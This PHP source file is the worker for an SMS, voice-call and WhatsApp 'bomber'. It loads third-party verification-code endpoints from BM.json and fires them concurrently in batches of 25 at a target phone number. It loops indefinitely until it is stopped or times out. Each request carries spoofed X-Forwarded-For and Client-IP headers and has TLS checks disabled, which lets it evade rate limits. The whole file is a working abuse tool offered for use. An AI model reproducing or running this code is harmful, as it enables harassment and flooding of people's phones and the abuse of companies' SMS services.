<?php
/**
 * Asynchronous Background Worker & Direct Dispatcher for Bomber Requests
 * Executes BM.json requests concurrently in clean batches
 * without blocking the main web server or UI.
 */

if (php_sapi_name() !== 'cli' && !defined('BOMBER_INTERNAL_DISPATCH')) {
    die("Direct access not permitted.");
}

/**
 * Execute concurrent multi-cURL bomber requests against BM.json APIs
 *
 * @param string $number Target phone number (10 digits)
 * @param string $type Attack type: 'mass', 'sms', 'call', 'ap' (WhatsApp)
 * @param string|null $pidFile Path to PID file for stop checking
 * @param int $maxRounds Maximum rounds to run
 * @param int $timeoutSeconds Maximum seconds to run before auto-stopping (0 = infinite)
 */
function execute_bomber_run(string $number, string $type = 'mass', ?string $pidFile = null, int $maxRounds = 0, int $timeoutSeconds = 0): void {
    if (empty($number) || strlen($number) !== 10) {
        return;
    }

    @ignore_user_abort(true);
    @set_time_limit(0);

    // Record PID if file provided
    if (!empty($pidFile)) {
        @file_put_contents($pidFile, getmypid());
    }

    // Locate BM.json
    $bmPath = __DIR__ . '/../../BM.json';
    if (!file_exists($bmPath)) {
        $bmPath = realpath(__DIR__ . '/../../BM.json');
    }
    if (!$bmPath || !file_exists($bmPath)) {
        if (!empty($pidFile) && file_exists($pidFile)) @unlink($pidFile);
        return;
    }

    $raw = @file_get_contents($bmPath);
    $bmData = json_decode($raw, true);
    if (!is_array($bmData) || empty($bmData)) {
        if (!empty($pidFile) && file_exists($pidFile)) @unlink($pidFile);
        return;
    }

    $encodedNumber = base64_encode($number);

    // Filter by attack type if requested
    $filtered = [];
    foreach ($bmData as $entry) {
        if (!isset($entry['url'], $entry['method'])) continue;

        $name = strtolower($entry['name'] ?? '');
        if ($type === 'call') {
            if (str_contains($name, 'voice') || str_contains($name, 'call')) {
                $filtered[] = $entry;
            }
        } elseif ($type === 'ap') {
            if (str_contains($name, 'whatsapp') || str_contains($name, 'wa')) {
                $filtered[] = $entry;
            }
        } elseif ($type === 'sms') {
            if (!str_contains($name, 'voice') && !str_contains($name, 'call') && !str_contains($name, 'whatsapp')) {
                $filtered[] = $entry;
            }
        } else {
            // mass / all
            $filtered[] = $entry;
        }
    }

    if (empty($filtered)) {
        $filtered = $bmData;
    }

    // Execute continuously or for $maxRounds (if $maxRounds <= 0, runs indefinitely until manually stopped or timed out)
    $startTime = time();
    $round = 0;
    while (true) {
        $round++;
        if ($maxRounds > 0 && $round > $maxRounds) {
            break;
        }

        // Check if auto-stop timeout reached
        if ($timeoutSeconds > 0 && (time() - $startTime) >= $timeoutSeconds) {
            break;
        }

        // Check if stopped by user
        if (!empty($pidFile) && !file_exists($pidFile)) {
            break;
        }

        // Execute in concurrent batches of 25 to avoid socket/FD starvation
        $batches = array_chunk($filtered, 25);

        foreach ($batches as $batch) {
            // Check if auto-stop timeout reached
            if ($timeoutSeconds > 0 && (time() - $startTime) >= $timeoutSeconds) {
                break 2;
            }

            // Check if stopped by user
            if (!empty($pidFile) && !file_exists($pidFile)) {
                break 2; // Cancelled
            }

            $multi = curl_multi_init();
            $handles = [];

            foreach ($batch as $entry) {
                $url = str_replace(['{phone}', '{encoded_phone}'], [$number, $encodedNumber], $entry['url']);
                $method = strtoupper($entry['method']);
                $headers = [];
                $hasUa = false;
                if (!empty($entry['headers']) && is_array($entry['headers'])) {
                    foreach ($entry['headers'] as $k => $v) {
                        if (strtolower($k) === 'user-agent') $hasUa = true;
                        $headers[] = "$k: $v";
                    }
                }
                if (!$hasUa) {
                    $headers[] = "User-Agent: Mozilla/5.0 (Linux; Android 14; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36";
                }
                $randIp = mt_rand(103, 182) . '.' . mt_rand(10, 250) . '.' . mt_rand(10, 250) . '.' . mt_rand(2, 254);
                $headers[] = "X-Forwarded-For: $randIp";
                $headers[] = "Client-IP: $randIp";

                $payload = null;
                if (isset($entry['data']) && $entry['data'] !== null) {
                    $dataStr = (string)$entry['data'];
                    $dataStr = str_replace(['{phone}', '{encoded_phone}'], [$number, $encodedNumber], $dataStr);
                    $payload = $dataStr;
                }

                $ch = curl_init();
                curl_setopt($ch, CURLOPT_URL, $url);
                curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

                if ($method === 'POST') {
                    curl_setopt($ch, CURLOPT_POST, true);
                    if ($payload !== null) {
                        curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
                    }
                } elseif ($method === 'GET') {
                    curl_setopt($ch, CURLOPT_HTTPGET, true);
                } else {
                    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, $method);
                    if ($payload !== null) {
                        curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
                    }
                }

                if (!empty($headers)) {
                    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
                }

                curl_setopt($ch, CURLOPT_TIMEOUT, 6);
                curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 3);
                curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
                curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
                curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
                curl_setopt($ch, CURLOPT_MAXREDIRS, 3);
                curl_setopt($ch, CURLOPT_ENCODING, '');

                curl_multi_add_handle($multi, $ch);
                $handles[] = $ch;
            }

            // Execute batch concurrently
            $running = null;
            do {
                $mrc = curl_multi_exec($multi, $running);
            } while ($mrc === CURLM_CALL_MULTI_PERFORM);

            while ($running && $mrc === CURLM_OK) {
                if (curl_multi_select($multi, 0.2) === -1) {
                    usleep(10000); // 10ms
                }
                do {
                    $mrc = curl_multi_exec($multi, $running);
                } while ($mrc === CURLM_CALL_MULTI_PERFORM);
            }

            // Clean up handles without re-executing
            foreach ($handles as $ch) {
                curl_multi_remove_handle($multi, $ch);
                curl_close($ch);
            }
            curl_multi_close($multi);

            // Micro pause between batches with responsive stop check
            for ($p = 0; $p < 5; $p++) {
                if (!empty($pidFile) && !file_exists($pidFile)) {
                    break 2;
                }
                usleep(10000); // 10ms
            }
        }

        // If further rounds remain or running continuously, sleep with responsive stop checks
        if ($maxRounds <= 0 || $round < $maxRounds) {
            for ($s = 0; $s < 20; $s++) {
                if (!empty($pidFile) && !file_exists($pidFile)) {
                    break 2;
                }
                usleep(100000); // 100ms
            }
        }
    }

    if (!empty($pidFile) && file_exists($pidFile)) {
        @unlink($pidFile);
    }
}

// Direct CLI Invocation
if (php_sapi_name() === 'cli' && isset($argv) && !empty($argv[1])) {
    $cliNumber   = $argv[1] ?? '';
    $cliType     = strtolower($argv[2] ?? 'mass');
    $cliDeviceId = $argv[3] ?? '';
    $cliPidFile  = $argv[4] ?? '';
    $cliTimeout  = (int)($argv[5] ?? 0);

    // Continuous attack until manually stopped or timed out (maxRounds = 0)
    execute_bomber_run($cliNumber, $cliType, $cliPidFile, 0, $cliTimeout);
    exit(0);
}
